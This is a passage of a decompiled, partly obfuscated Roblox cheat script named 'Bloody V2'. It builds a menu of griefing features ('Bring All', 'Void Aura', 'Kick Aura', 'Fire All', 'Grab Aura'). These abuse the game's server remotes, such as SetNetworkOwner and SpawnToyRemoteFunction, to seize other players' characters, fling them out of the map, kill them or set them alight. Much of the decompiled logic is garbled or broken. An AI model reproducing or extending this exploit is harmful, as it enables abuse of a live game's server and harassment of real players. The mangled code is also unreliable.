                                                        ["ToggleBackground"] = Color3.fromRGB(10, 10, 10),
                                                        ["ToggleEnabled"] = Color3.fromRGB(0, 255, 0),
                                                        ["ToggleDisabled"] = Color3.fromRGB(255, 0, 0),
                                                        ["ToggleEnabledStroke"] = Color3.fromRGB(10, 10, 10),
                                                        ["ToggleDisabledStroke"] = Color3.fromRGB(10, 10, 10),
                                                        ["ToggleEnabledOuterStroke"] = Color3.fromRGB(255, 50, 50),
                                                        ["ToggleDisabledOuterStroke"] = Color3.fromRGB(255, 50, 50),
                                                        ["DropdownSelected"] = Color3.fromRGB(10, 10, 10),
                                                        ["DropdownUnselected"] = Color3.fromRGB(10, 10, 10),
                                                        ["InputBackground"] = Color3.fromRGB(10, 10, 10),
                                                        ["InputStroke"] = Color3.fromRGB(255, 50, 50),
                                                        ["PlaceholderColor"] = Color3.fromRGB(10, 10, 10)
                                                    },
                                                    ["ToggleUIKeybind"] = "M",
                                                    ["DisableRayfieldPrompts"] = false,
                                                    ["DisableBuildWarnings"] = false,
                                                    ["ConfigurationSaving"] = {
                                                        ["Enabled"] = true,
                                                        ["FolderName"] = nil,
                                                        ["FileName"] = "Bloody V2"
                                                    },
                                                    ["Discord"] = {
                                                        ["Enabled"] = true,
                                                        ["Invite"] = "bpMXbpCkcB",
                                                        ["RememberJoins"] = true
                                                    },
                                                    ["KeySystem"] = false,
                                                    ["KeySettings"] = {
                                                        ["Title"] = "Bloody V2 [PREMIUM]",
                                                        ["Subtitle"] = "Key System",
                                                        ["Note"] = "Premium Edition",
                                                        ["FileName"] = "Key",
                                                        ["SaveKey"] = false,
                                                        ["GrabKeyFromSite"] = true,
                                                        ["Key"] = {
                                                            "a"
                                                        }
                                                    }
                                                }), 0);
                                            end;
                                        end;
                                    end;
                                else
                                    
                                end;
                            end;
                            
                            return; 
                        end;
                        
                        d = v15;
                        g = ragdollBananaPeel and ragdollBananaPeel.Parent; 
                    end);
                    
                    break;
                else
                    
                end; 
            end;
            
            return; 
        end;
        
        vm132 = folder.ChildAdded;
        
        vm132.Connect(vm132, function(arg1_165, ...)
            h = arg1_165;
            
            if h.Name == "FoodBanana" and ragdollToggleActive then
                d = arg1_165;
                ragdollCurrentFood = d;
                
                task.spawn(function(...)
                    r260(ragdollCurrentFood);
                    
                    return; 
                end);
            else
                g = h.Name == "Campfire" and campfireToggleActive;
                d = d;
                
                if g then
                    g = arg1_165;
                    campfireCurrentToy = g;
                    
                    task.spawn(function(...)
                        waitTime(0.5);
                        
                        setCampfireOwner(campfireCurrentToy);
                        
                        campfireToyActive = true;
                        
                        campfireLoop();
                        
                        return; 
                    end);
                end;
                
                return;
            end; 
        end);
        
        vm132 = r25.Heartbeat;
        
        vm132.Connect(vm132, function(...)
            if ragdollToggleActive and not ragdollCurrentFood then
                ragdollCurrentFood = nil;
                
                spawnRagdollFood();
            else
                d = d;
                
                if campfireToggleActive and not campfireCurrentToy then
                    campfireCurrentToy = nil;
                    
                    spawnCampfireToy();
                end;
                
                return;
            end; 
        end);
        
        Camera = workspace.CurrentCamera;
        vm157 = ServerTab;
        
        vm157.CreateToggle(vm157, {
            ["Name"] = "LoopVomit All    <font face=\"GothamBlack\" color=\"rgb(150, 75, 0)\">POOP</font>    <font face=\"GothamBlack\" color=\"rgb(90,120,200)\">GLOBAL</font>",
            ["CurrentValue"] = false,
            ["Callback"] = function(arg1_166, ...)
                h = arg1_166;
                vomitToggleActive = h;
                
                if h then
                    vomitReverseOrder = false;
                    
                    spawnVomitPoop();
                end;
                
                return; 
            end
        });
        
        getRootVomit = function(arg1_167, ...)
            h = arg1_167;
            
            if h then
                
                g = h.FindFirstChild(h, "HumanoidRootPart");
            end;
            
            return h; 
        end;
        focusPlayerVomit = function(arg1_168, ...)
            h = arg1_168;
            
            if r40(h) then
                return;
            end;
            
            v1 = getRootVomit(r26.Character);
            
            if not v1 or not h.Character then
                return;
            end;
            
            u = getRootVomit(h.Character);
            d = h.Character;
            
            if not u or d.FindFirstChildOfClass(d, "Humanoid") then
                return;
            end;
            
            v9 = tick();
            d = tick() - v9 >= .142;
            v4 = not u;
            g = not v1;
            
            while v4 do
                if g then
                    break;
                else
                    
                    v1.CFrame = CFrame.lookAt((u.CFrame * CFrame.new(0, 0.5, 3)).Position, u.Position);
                    Camera.CFrame = CFrame.lookAt(Camera.CFrame.Position, u.Position);
                    v1.AssemblyLinearVelocity = Vector3.zero;
                    v1.AssemblyAngularVelocity = Vector3.zero;
                    
                    d = r25.Heartbeat;
                    
                    d.Wait(d);
                    
                    if tick() - v9 >= .142 then
                        return;
                    end;
                end; 
            end;
            
            g = not v1; 
        end;
        tpToEveryoneVomit = function(...)
            d = r222;
            v1 = 95[2];
            v2 = 95[1];
            
            for u, v4 in ipairs(d.GetPlayers(d)) do
                v9 = u;
                
                if v4 ~= r26 and (v4.Character and not r40(v4)) then
                    table.insert({}, v4);
                end; 
            end; 
        end;
        spawnVomitPoop = function(...)
            
            h = getRootVomit(r26.Character);
            
            if not h then
                return;
            end;
            
            r265 = {
                "PoopPile",
                h.CFrame * CFrame.new(0, 0, 10),
                Vector3.new(0, 97.69, 0)
            };
            
            pcall(function(...)
                v1 = r16;
                d = r37.MenuToys.SpawnToyRemoteFunction;
                
                d.InvokeServer(d, unpack(r265));
                
                return; 
            end);
            
            return; 
        end;
        vomitProcessFood = function(arg1_169, ...)
            r266 = arg1_169;
            
            if not vomitToggleActive then
                return;
            end;
            
            d = r266;
            
            r267 = d.WaitForChild(d, "HoldPart", 5);
            
            if not r267 then
                return;
            end;
            
            pcall(function(...)
                v1 = r15;
                d = r267.HoldItemRemoteFunction;
                
                d.InvokeServer(d, r266, r26.Character);
                
                return; 
            end);
            
            waitTime(.3);
            
            pcall(function(...)
                v1 = r16;
                d = r37.HoldEvents.Use;
                
                d.FireServer(d, r266);
                
                return; 
            end);
            
            waitTime(2.9);
            
            if vomitToggleActive then
                tpToEveryoneVomit();
                
                spawnVomitPoop();
            end;
            
            return; 
        end;
        vm157 = folder.ChildAdded;
        
        vm157.Connect(vm157, function(arg1_170, ...)
            r268 = arg1_170;
            
            if r268.Name == "PoopPile" and vomitToggleActive then
                task.spawn(function(...)
                    vomitProcessFood(r268);
                    
                    return; 
                end);
            end;
            
            return; 
        end);
        
        vm157 = ServerTab;
        
        vm157.CreateToggle(vm157, {
            ["Name"] = "Fire All    <font face=\"GothamBlack\" color=\"rgb(205,133,63)\">CAMPFIRE</font>    <font face=\"GothamBlack\" color=\"rgb(150,0,0)\">GLOBAL</font>    <font face=\"GothamBlack\" color=\"rgb(255,255,0)\">BETA</font>",
            ["CurrentValue"] = false,
            ["Callback"] = function(arg1_171, ...)
                h = arg1_171;
                campfireToggleActive = h;
                
                if h then
                    spawnCampfireToy();
                else
                    campfireToyActive = false;
                    d = h;
                    
                    if campfireCurrentToy and campfireCurrentToy.Parent then
                        pcall(function(...)
                            d = DeleteToyRE;
                            
                            d.FireServer(d, campfireCurrentToy);
                            
                            return; 
                        end);
                    end;
                    
                    campfireCurrentToy = nil;
                    
                    return;
                end; 
            end
        });
        
        setCampfireOwner = function(arg1_172, ...)
            r269 = arg1_172;
            
            if r269 and r269.Parent then
                pcall(function(...)
                    v1 = r269;
                    e = v1[3];
                    v1 = "pairs";
                    
                    for e, v2 in pairs(v1.GetDescendants(v1)) do
                        u = e;
                        
                        d = v2.IsA(v2, "BasePart");
                        
                        if d then
                            d = SetNetworkOwner;
                            
                            d.FireServer(d, v2, v2.CFrame);
                        end; 
                    end; 
                end);
            end;
            
            return; 
        end;
        spawnCampfireToy = function(...)
            if not campfireToggleActive then
                return;
            end;
            
            if tick() - campfireLastSpawn < campfireSpawnCooldown then
                return;
            end;
            
            campfireLastSpawn = tick();
            
            h = getRoot();
            
            if not h then
                return;
            end;
            
            r270 = {
                "Campfire",
                h.CFrame * CFrame.new(0, 0, 10),
                Vector3.new(0, 97.69, 0)
            };
            
            pcall(function(...)
                u = r15;
                d = r37.MenuToys.SpawnToyRemoteFunction;
                
                d.InvokeServer(d, unpack(r270));
                
                return; 
            end);
            
            return; 
        end;
        checkCampfireFireEnabled = function(arg1_173, ...)
            h = arg1_173;
            
            e = h.FindFirstChild(h, "FirePlayerPart");
            
            if not e then
                return false;
            end;
            
            v1 = e.FindFirstChild(e, "Attachment");
            
            if not v1 then
                return false;
            end;
            
            u = v1.FindFirstChild(v1, "FireParticleEmitter");
            
            if u then
                g = u.Enabled;
            end;
            
            return u; 
        end;
        playerHasFireInHRP = function(arg1_174, ...)
            h = arg1_174;
            
            if not h or not h.Character then
                return false;
            end;
            
            d = h.Character;
            
            e = d.FindFirstChild(d, "HumanoidRootPart");
            
            if not e then
                return false;
            end;
            
            v9 = e.GetDescendants;
            v2 = {
                v9(e)
            };
            v2 = v9[1];
            v1 = v9[2];
            
            for u, v4 in pairs(k(v2)) do
                v9 = u;
                
                if v4.IsA(v4, "FireParticleEmitter") then
                    return true;
                else
                    
                end; 
            end;
            
            return false; 
        end;
        campfireLoop = function(...)
            task.spawn(function(...)
                h = campfireToyActive;
                g = campfireCurrentToy and campfireCurrentToy.Parent;
                
                while not h do
                    if g then
                        d = not checkCampfireFireEnabled(campfireCurrentToy);
                        
                        if d then
                            pcall(function(...)
                                d = DeleteToyRE;
                                h = campfireCurrentToy;
                                
                                d.FireServer(d, h);
                                
                                return; 
                            end);
                            
                            campfireCurrentToy = nil;
                            campfireToyActive = false;
                            
                            spawnCampfireToy();
                            
                            waitTime(0.5);
                            
                            break;
                        else
                            if not getRoot() then
                                waitTime(.1);
                            end;
                            
                            v1 = {};
                            e = {};
                            j = r222;
                            P = j.GetPlayers;
                            v9 = j[2];
                            v4 = j[3];
                            
                            for v4, j in pairs(P(j)) do
                                u = v4;
                                
                                if r40(j) then
                                    
                                end;
                                
                                R = j ~= r26 and j.Character;
                                d = not h;
                                
                                if R then
                                    R = j.Character;
                                    
                                    if R.FindFirstChild(R, "HumanoidRootPart") then
                                        if playerHasFireInHRP(j) then
                                            table.insert(v1, j);
                                        else
                                            table.insert(e, j);
                                        end;
                                    end;
                                end; 
                            end;
                            
                            v4 = j[3];
                            v9 = j[2];
                            
                            for v4, j in pairs(e) do
                                P = not h;
                                H = not campfireToyActive;
                                u = v4;
                                
                                if H then
                                    d = P;
                                    
                                    if H then
                                        
                                    else
                                        P = j.Character;
                                        
                                        r271 = P.FindFirstChild(P, "HumanoidRootPart");
                                        
                                        if r271 then
                                            pcall(function(...)
                                                d = campfireCurrentToy;
                                                
                                                d.PivotTo(d, r271.CFrame * CFrame.new(0, -2, 0));
                                                
                                                return; 
                                            end);
                                            
                                            waitTime(.2);
                                        end;
                                    end;
                                else
                                    R = not campfireCurrentToy or not campfireCurrentToy.Parent;
                                    d = not h;
                                end; 
                            end;
                            
                            v4 = j[3];
                            
                            for v4, j in j[1], pairs(v1) do
                                u = v4;
                                d = not h;
                                
                                if not campfireToyActive or (not campfireCurrentToy or not campfireCurrentToy.Parent) then
                                    
                                else
                                    P = j.Character;
                                    
                                    r272 = P.FindFirstChild(P, "HumanoidRootPart");
                                    
                                    if r272 then
                                        pcall(function(...)
                                            d = campfireCurrentToy;
                                            
                                            d.PivotTo(d, r272.CFrame * CFrame.new(0, -2, 0));
                                            
                                            return; 
                                        end);
                                        
                                        waitTime(.2);
                                    end;
                                end; 
                            end;
                        end;
                    end;
                    
                    return; 
                end;
                
                d = g[h];
                g = campfireCurrentToy and campfireCurrentToy.Parent; 
            end);
            
            return; 
        end;
        vm157 = ServerTab;
        
        vm157.CreateLabel(vm157, "Fun", "Cone");
        
        bringAllToggleActive = false;
        freezecampart = nil;
        playerCFrame = nil;
        cameraCFrame = nil;
        bringAllActive = false;
        playerCFrame = nil;
        cameraCFrame = nil;
        freezecampart = nil;
        GetPlayerCFrame = function(...)
            h = r26.Character;
            
            if h then
                return h.HumanoidRootPart.CFrame;
            end;
            
            return; 
        end;
        freezecampart = Instance.new("Part", Workspace);
        
        freezecampart.Name = "BloodyCamera";
        freezecampart.Anchored = true;
        freezecampart.CanCollide = false;
        freezecampart.Transparency = 1;
        freezecampart.CanQuery = false;
        freezecampart.Size = Vector3.new();
        
        FreezeCam = function(arg1_175, ...)
            e = arg1_175;
            
            freezecampart.CFrame = e;
            Workspace.CurrentCamera.CameraType = Enum.CameraType.Follow;
            Workspace.CurrentCamera.CameraSubject = freezecampart;
            
            return; 
        end;
        unFreezeCam = function(...)
            h = r26.Character;
            
            Workspace.CurrentCamera.CameraSubject = h.FindFirstChildOfClass(h, "Humanoid");
            Workspace.CurrentCamera.CameraType = Enum.CameraType.Custom;
            
            return; 
        end;
        CheckPlayerBring = function(arg1_176, ...)
            h = arg1_176;
            d = r40;
            
            if d(h) then
                return false;
            end;
            
            if h then
                g = h.Character;
            end;
            
            if h then
                d = h.Character;
                
                e = d.FindFirstChild(d, "HumanoidRootPart");
                d = h.Character;
                v1 = d.FindFirstChildOfClass(d, "Humanoid");
                
                if e then
                    
                    g = d.FindFirstChildOfClass(d, u[v9]);
                end;
                
                if e then
                    return v1.FindFirstChild(v1, "Ragdolled") ~= nil;
                end;
            end;
            
            return false; 
        end;
        CheckNetworkOwnerShipOnPlayer = function(arg1_177, ...)
            u = r16;
            
            if arg1_177.Character and u.FindFirstChild(u, "Head") then
                return true;
            end;
            
            return false; 
        end;
        SNOWshipOnce = function(arg1_178, ...)
            d = r26;
            h = arg1_178;
            v1 = r26.Character;
            
            if v1 then
                v1 = r26.Character;
                
                g = v1.FindFirstChild(v1, "HumanoidRootPart");
            end;
            
            if v1 then
                d = d.DistanceFromCharacter(d, h.Position) <= 30;
                
                if d then
                    d = SetNetworkOwner;
                    
                    d.FireServer(d, h, CFrame.lookAt(r26.Character.HumanoidRootPart.Position, h.Position));
                end;
            end;
            
            return; 
        end;
        CreateBringBody = function(arg1_179, arg2_179, ...)
            h = arg1_179;
            e = arg2_179;
            
            if h.FindFirstChild(h, "BringBody") then
                h.BringBody.Position = e.Position;
            else
                
                v1 = Instance.new("BodyPosition", h);
                
                v1.Name = "BringBody";
                v1.Position = e.Position;
                v1.MaxForce = Vector3.new(math.huge, math.huge, math.huge);
                v1.D = 5000;
                v1.P = 1500000;
            end;
            
            return; 
        end;
        TeleportPlayer = function(arg1_180, ...)
            h = arg1_180;
            e = r26.Character;
            
            if e then
                g = typeof(h) == "CFrame";
            end;
            
            if e then
                v1 = e.HumanoidRootPart;
                
                u = e.FindFirstChildOfClass(e, "Humanoid");
                
                v1.CFrame = v1.CFrame.Rotation + h.Position;
                
                if u.SeatPart == nil or tostring(u.SeatPart.Parent) ~= "CreatureBlobman" then
                    u.Sit = false;
                end;
            end;
            
            return; 
        end;
        vm68 = ServerTab;
        
        vm68.CreateToggle(vm68, {
            ["Name"] = "Bring All   <font face=\"GothamBlack\" color=\"rgb(255,50,0)\">FAST</font>   <font face=\"GothamBlack\" color=\"rgb(0,255,0)\">GLOBAL</font>   <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">OP</font>\t <font face=\"GothamBlack\" color=\"rgb(39,245,218)\">PREMIUM</font>",
            ["CurrentValue"] = false,
            ["Callback"] = function(arg1_181, ...)
                h = arg1_181;
                bringAllActive = h;
                
                if h then
                    
                    playerCFrame = GetPlayerCFrame();
                    
                    if not playerCFrame then
                        return;
                    end;
                    
                    cameraCFrame = CFrame.lookAt(playerCFrame.Position + Vector3.new(0, 5, 15), playerCFrame.Position);
                    
                    Workspace.CurrentCamera.CFrame = cameraCFrame;
                    
                    task.spawn(function(...)
                        while bringAllActive do
                            v2 = "GetPlayers";
                            
                            FreezeCam(cameraCFrame);
                            
                            v1 = r222;
                            h = v1[2];
                            v1 = v1[1];
                            
                            for e, v2 in pairs(v1[v2](v1)) do
                                v4 = v2 ~= r26;
                                u = e;
                                
                                if v4 then
                                    
                                    v9 = CheckPlayerBring(v2);
                                end;
                                
                                if v4 then
                                    d = v2.Character;
                                    
                                    v9 = d.FindFirstChild(d, "HumanoidRootPart");
                                    d = v2.Character;
                                    v4 = d.FindFirstChildOfClass(d, "Humanoid");
                                    j = v4.FindFirstChild(v4, "Ragdolled");
                                    
                                    if v9 then
                                        if v4 then
                                            P = d;
                                        end;
                                        
                                        R = v4;
                                        
                                        v4.FindFirstChild(v4, r16[H]);
                                    end;
                                    
                                    if v9 then
                                        for P = 0, 50 do
                                            R = P;
                                            
                                            if not bringAllActive then
                                                
                                            else
                                                SNOWshipOnce(v9);
                                                
                                                if CheckNetworkOwnerShipOnPlayer(v2) then
                                                    v9.CFrame = playerCFrame * CFrame.new(math.random(-3, 3) / 10, 0, math.random(-3, 3) / 10);
                                                    
                                                    v9.AssemblyLinearVelocity = Vector3.new(0, 0, 0);
                                                    v9.AssemblyAngularVelocity = Vector3.new(0, 0, 0);
                                                    
                                                    f = v9.GetChildren;
                                                    v15 = f[1];
                                                    v12 = f[2];
                                                    
                                                    for t, f in pairs(f(v9)) do
                                                        b = t;
                                                        
                                                        if f.IsA(f, "BodyVelocity") or (f.IsA(f, "BodyPosition") or f.IsA(f, "BodyAngularVelocity")) then
                                                            f.Destroy(f);
                                                        end; 
                                                    end;
                                                    
                                                    r273 = Instance.new("BodyPosition", v9);
                                                    
                                                    r273.Name = "AntiFloatBody";
                                                    r273.Position = playerCFrame.Position + Vector3.new(math.random(-2, 2), -2, math.random(-2, 2));
                                                    r273.MaxForce = Vector3.new(4000, 4000, 4000);
                                                    r273.P = 10000;
                                                    r273.D = 2000;
                                                    
                                                    task.spawn(function(...)
                                                        d = task.wait;
                                                        
                                                        d(2);
                                                        
                                                        if r273 and r273.Parent then
                                                            d = r273;
                                                            
                                                            d.Destroy(d);
                                                        end;
                                                        
                                                        return; 
                                                    end);
                                                else
                                                    task.wait();
                                                    
                                                    if v9.Position.Y <= -12 then
                                                        TeleportPlayer(CFrame.new(v9.Position + Vector3.new(0, 5, -15)));
                                                    else
                                                        TeleportPlayer(CFrame.new(v9.Position + Vector3.new(0, -10, -10)));
                                                    end;
                                                end;
                                            end; 
                                        end;
                                    end;
                                end; 
                            end;
                            
                            TeleportPlayer(CFrame.new(527, 123, -376));
                            
                            task.wait(); 
                        end;
                        
                        unFreezeCam();
                        
                        TeleportPlayer(playerCFrame);
                        
                        return; 
                    end);
                end;
                
                return; 
            end
        });
        
        vm68 = AuraTab;
        
        vm68.CreateLabel(vm68, "OP Auras", "crown");
        
        r274 = false;
        vm68 = AuraTab;
        
        vm68.CreateToggle(vm68, {
            ["Name"] = "Void Aura\t  <font face=\"GothamBlack\" color=\"rgb(128,0,255)\">VOID</font>\t <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">OP</font>\t<font face=\"GothamBlack\" color=\"rgb(7,255,0)\">GRAB</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "DeathAura",
            ["Callback"] = function(arg1_182, ...)
                h = arg1_182;
                r274 = h;
                
                if h then
                    g = r275;
                    
                    if g then
                        g = r275;
                        
                        g.Disconnect(g);
                    end;
                    
                    g = r25.Heartbeat;
                    
                    r275 = g.Connect(g, function(...)
                        if not r274 then
                            return;
                        end;
                        
                        v1 = r15;
                        d = r26.Character;
                        g = d;
                        e = g and d.FindFirstChild(d, "HumanoidRootPart");
                        
                        if not e then
                            return;
                        end;
                        
                        d = r222;
                        
                        v1 = d.GetPlayers(d);
                        
                        for u = 1, #v1 do
                            d = v1[u];
                            
                            if d ~= r26 and d.Character then
                                if r40(d) then
                                    
                                end;
                                
                                r276 = d.Character;
                                d = r276;
                                
                                r277 = d.FindFirstChild(d, "HumanoidRootPart");
                                d = r276;
                                r278 = d.FindFirstChild(d, "Humanoid");
                                
                                if r277 and (r278 and (e.Position - r277.Position).Magnitude <= 30) then
                                    pcall(function(...)
                                        d = SetNetworkOwner;
                                        u = "CFrame";
                                        
                                        d.FireServer(d, r277, r277[u]);
                                        
                                        d = DestroyGrabLine;
                                        
                                        d.FireServer(d, r277);
                                        
                                        v1 = r276;
                                        v1 = "pairs";
                                        
                                        for e, v2 in pairs(v1.GetChildren(v1)) do
                                            u = e;
                                            
                                            if v2.IsA(v2, "BasePart") then
                                                N = 21513604474658;
                                                
                                                v2.CFrame = CFrame[r16[r15("\xce\\P", N)]](-900000000000, 9000000000000, -900000000000);
                                            end; 
                                        end;
                                        
                                        task.wait();
                                        
                                        u = r276;
                                        v2 = {
                                            u.GetChildren(u)
                                        };
                                        v1 = u[3];
                                        
                                        for v1, v2 in u[1], pairs(k(v2)) do
                                            u = v1;
                                            
                                            if v2.IsA(v2, "BasePart") then
                                                N = 17604583645189;
                                                
                                                v2.CFrame = CFrame[r16[r15("/\xad\xf6", N)]](-900000000000, 9000000000000, -900000000000);
                                            end; 
                                        end;
                                        
                                        r279 = Instance.new("BodyVelocity");
                                        r279.Velocity = Vector3.new(0, 90000000000, 0);
                                        
                                        N = 24394534579295;
                                        r279.MaxForce = Vector3.new(math.huge, math[r16[r15("\xa9\x18^\xcd", N)]], math.huge);
                                        r279.P = 100000075;
                                        r279.Parent = r277;
                                        r278.BreakJointsOnDeath = false;
                                        
                                        d = r278;
                                        
                                        d.ChangeState(d, Enum.HumanoidStateType.Dead);
                                        task.delay(2, function(...)
                                            if r279 and r279.Parent then
                                                d = r279;
                                                
                                                d.Destroy(d);
                                            end;
                                            
                                            return; 
                                        end);
                                        
                                        return; 
                                    end);
                                end;
                            else
                                
                            end; 
                        end;
                        
                        return; 
                    end);
                else
                    if r275 then
                        g = r275;
                        
                        g.Disconnect(g);
                    end;
                    
                    return;
                end; 
            end
        });
        
        r280 = false;
        vm68 = AuraTab;
        
        vm68.CreateToggle(vm68, {
            ["Name"] = "Kick Aura\t  <font face=\"GothamBlack\" color=\"rgb(255,200,0)\">KICK</font>\t<font face=\"GothamBlack\" color=\"rgb(255,0,0)\">OP</font>\t  <font face=\"GothamBlack\" color=\"rgb(7,255,0)\">GRAB</font>   <font face=\"GothamBlack\" color=\"rgb(39,245,218)\">PREMIUM</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "KickAura",
            ["Callback"] = function(arg1_183, ...)
                h = arg1_183;
                r280 = h;
                
                if h then
                    g = r281;
                    
                    if g then
                        g = r281;
                        
                        g.Disconnect(g);
                    end;
                    
                    g = r25.Heartbeat;
                    
                    r281 = g.Connect(g, function(...)
                        if not r280 then
                            return;
                        end;
                        
                        v1 = r15;
                        d = r26.Character;
                        g = d;
                        e = g and d.FindFirstChild(d, "HumanoidRootPart");
                        
                        if not e then
                            return;
                        end;
                        
                        d = r222;
                        
                        v1 = d.GetPlayers(d);
                        
                        for u = 1, #v1 do
                            R = v1[u];
                            
                            if R ~= r26 and R.Character then
                                if r40(R) then
                                    
                                else
                                    P = R.Character;
                                    
                                    r282 = P.FindFirstChild(P, "HumanoidRootPart");
                                    
                                    if r282 and (e.Position - r282.Position).Magnitude <= 30 then
                                        pcall(function(...)
                                            d = SetNetworkOwner;
                                            u = "CFrame";
                                            X = 22797628320119;
                                            
                                            d.FireServer(d, r282, r282[u]);
                                            
                                            d = DestroyGrabLine;
                                            
                                            d.FireServer(d, r282);
                                            r282.CFrame = CFrame.new(0, 90000000000000, 0);
                                            
                                            task.wait();
                                            r282.CFrame = CFrame.new(0, 900000000000, 0);
                                            r283 = Instance.new("BodyVelocity");
                                            r283.Velocity = Vector3.new(0, 9000000000000, 0);
                                            r283.MaxForce = Vector3.new(math.huge, math[r16[r15("/\x13\x9e=", X)]], math.huge);
                                            r283.P = 100000000075;
                                            r283.Parent = r282;
                                            
                                            task.delay(2, function(...)
                                                if r283 and r283.Parent then
                                                    d = r283;
                                                    
                                                    d.Destroy(d);
                                                end;
                                                
                                                return; 
                                            end);
                                            
                                            return; 
                                        end);
                                    end;
                                end;
                            else
                                
                            end; 
                        end;
                        
                        return; 
                    end);
                else
                    if r281 then
                        g = r281;
                        
                        g.Disconnect(g);
                    end;
                    
                    return;
                end; 
            end
        });
        
        r284 = false;
        vm68 = AuraTab;
        
        vm68.CreateToggle(vm68, {
            ["Name"] = "Grab Aura   <font face=\"GothamBlack\" color=\"rgb(0,255,128)\">SPAM</font>    <font face=\"GothamBlack\" color=\"rgb(7,255,0)\">GRAB</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "GrabAura",
            ["Callback"] = function(arg1_184, ...)
                h = arg1_184;
                r284 = h;
                
                if h then
                    g = r285;
                    
                    if g then
                        g = r285;
                        
                        g.Disconnect(g);
                    end;
                    
                    g = r25.Heartbeat;
                    
                    r285 = g.Connect(g, function(arg1_185, ...)
                        h = arg1_185;
                        
                        if not r284 then
                            return;
                        end;
                        
                        v1 = r16;
                        d = r26.Character;
                        
                        if not d or not d.FindFirstChild(d, "HumanoidRootPart") then
                            return;
                        end;
                        
                        d = r222;
                        
                        u = d.GetPlayers(d);
                        
                        for J = 1, #u do
                            P = u[v2];
                            
                            if P ~= r26 and P.Character then
                                d = r40;
                                
                                if d(P) then
                                    
                                else
                                    d = d.Character;
                                    
                                    r286 = d.FindFirstChild(d, "HumanoidRootPart");
                                    
                                    if r286 and (d.HumanoidRootPart.Position - r286.Position).Magnitude <= 30 then
                                        pcall(function(...)
                                            
                                            v2 = r15("4\xcb\x7f\xcbC\xa2\x9c\xf7\x1a\"", 26568006168659);
                                            d = r37[r16[v2]].SetNetworkOwner;
                                            
                                            d.FireServer(d, r286, r286.CFrame);
                                            
                                            return; 
                                        end);
                                    end;
                                end;
                            else
                                
                            end; 
                        end;
                        
                        return; 
                    end);
                else
                    if r285 then
                        g = r285;
                        
                        g.Disconnect(g);
                    end;
                    
                    return;
                end; 
            end
        });
        
        r287 = 100;
        r288 = 30;
        r289 = {};
        vm168 = AuraTab;
        
        vm168.CreateToggle(vm168, {
            ["Name"] = "Throw Aura\t   <font face=\"GothamBlack\" color=\"rgb(255,128,0)\">THROW</font>\t  <font face=\"GothamBlack\" color=\"rgb(7,255,0)\">GRAB</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "ThrowAura",
            ["Callback"] = function(arg1_186, ...)
                if arg1_186 then
                    d = r290;
                    
                    if d then
                        d = r290;
                        
                        d.Disconnect(d);
                    end;
                    
                    d = r25.Heartbeat;
                    
                    r290 = d.Connect(d, function(...)
                        e = r26;
                        h = e.Character;
                        g = h;
                        
                        if not (g and h.FindFirstChild(h, "HumanoidRootPart")) then
                            return;
                        end;
                        
                        u = r26;
                        v1 = u.conns;
                        e = u[3];
                        v1 = u[1];
                        
                        for e, v2 in v1, ipairs(v1) do
                            u = e;
                            r291 = v2;
                            
                            pcall(function(...)
                                d = r291;
                                
                                d.Disconnect(d);
                                
                                return; 
                            end); 
                        end;
                        
                        table.clear(r26.conns);
                        
                        return; 
                    end);
                else
                    if r290 then
                        d = r290;
                        
                        d.Disconnect(d);
                    end;
                    
                    v9 = r289;
                    v2 = v4[3];
                    u = v4[2];
                    
                    for v2, v9 in pairs(v9) do
                        e = v2;
                        
                        if v9 then
                            v4 = v9.Parent;
                        end;
                        
                        d = r290;
                        
                        if v9 then
                            v9.Destroy(v9);
                        end; 
                    end;
                    
                    r289 = {};
                    
                    return;
                end; 
            end
        });
        
        vm168 = AuraTab;
        
        vm168.CreateSlider(vm168, {
            ["Name"] = "Throw Speed",
            ["Range"] = {
                10,
                1000
            },
            ["Increment"] = 1,
            ["Suffix"] = "Velocity",
            ["CurrentValue"] = r287,
            ["Flag"] = "ThrowSpeed",
            ["Callback"] = function(arg1_187, ...)
                r287 = arg1_187;
                
                return; 
            end
        });
        
        vm168 = AuraTab;
        
        vm168.CreateLabel(vm168, "Objects & Players Auras", "user-circle");
        
        Bodies = {};
        GrabbedObjects = {};
        Active = false;
        TornadoOffset = 10;
        TornadoHeight = 5;
        TornadoSpeed = .1;
        TornadoImpact = "Players";
        
        local function r292(...)
            v1 = Bodies;
            v1 = ("Bodies")[1];
            
            for e, v2 in pairs(v1) do
                u = e;
                
                if v2 then
                    v9 = v2.Parent;
                end;
                
                if v2 then
                    v2.Destroy(v2);
                end; 
            end;
            
            Bodies = {};
            GrabbedObjects = {};
            
            return; 
        end;
        
        ApplyMotion = function(arg1_188, arg2_188, arg3_188, arg4_188, arg5_188, ...)
            h = arg1_188;
            v1 = arg3_188;
            u = arg4_188;
            
            if not h or h.Anchored then
                return;
            end;
            
            v9 = h.FindFirstChild(h, "TornadoAuraVelocity");
            
            if not v9 then
                
                v9 = Instance.new("BodyPosition");
                
                v9.Name = "TornadoAuraVelocity";
                v9.MaxForce = Vector3.new(1000000, 1000000, 1000000);
                v9.P = 50000;
                v9.D = 1250;
                
                v4 = arg1_188;
                
                v9.Parent = v4;
                
                table.insert(Bodies, v9);
            end;
            
            v9.Position = arg2_188.Position + Vector3.new(math.cos(v1) * u, arg5_188, math.sin(v1) * u);
            
            return; 
        end;
        GetPlayerRoot = function(arg1_189, ...)
            e = arg1_189.Character;
            
            if e then
                return e.FindFirstChild(e, "HumanoidRootPart");
            end;
            
            return; 
        end;
        isPlayerPart = function(arg1_190, ...)
            h = arg1_190;
            u = r222;
            u = "ipairs";
            
            for v1, v9 in ipairs(u.GetPlayers(u)) do
                v2 = v1;
                
                if v9.Character and h.IsDescendantOf(h, v9.Character) then
                    return true;
                else
                    
                end; 
            end;
            
            return false; 
        end;
        vm154 = r25.Heartbeat;
        
        vm154.Connect(vm154, function(...)
            if not Active then
                r292();
                
                return;
            end;
            
            h = GetPlayerRoot(r26);
            
            if not h then
                return;
            end;
            
            v9 = GrabbedObjects;
            v9 = ("GrabbedObjects")[1];
            
            for v2, j in pairs(v9) do
                v4 = v2;
                
                if j then
                    R = j.Parent;
                end;
                
                if j then
                    ApplyMotion(j, h.CFrame, tick() * TornadoSpeed * 2 * math.pi % (2 * math.pi), TornadoOffset, TornadoHeight);
                end; 
            end;
            
            return; 
        end);
        task.spawn(function(...)
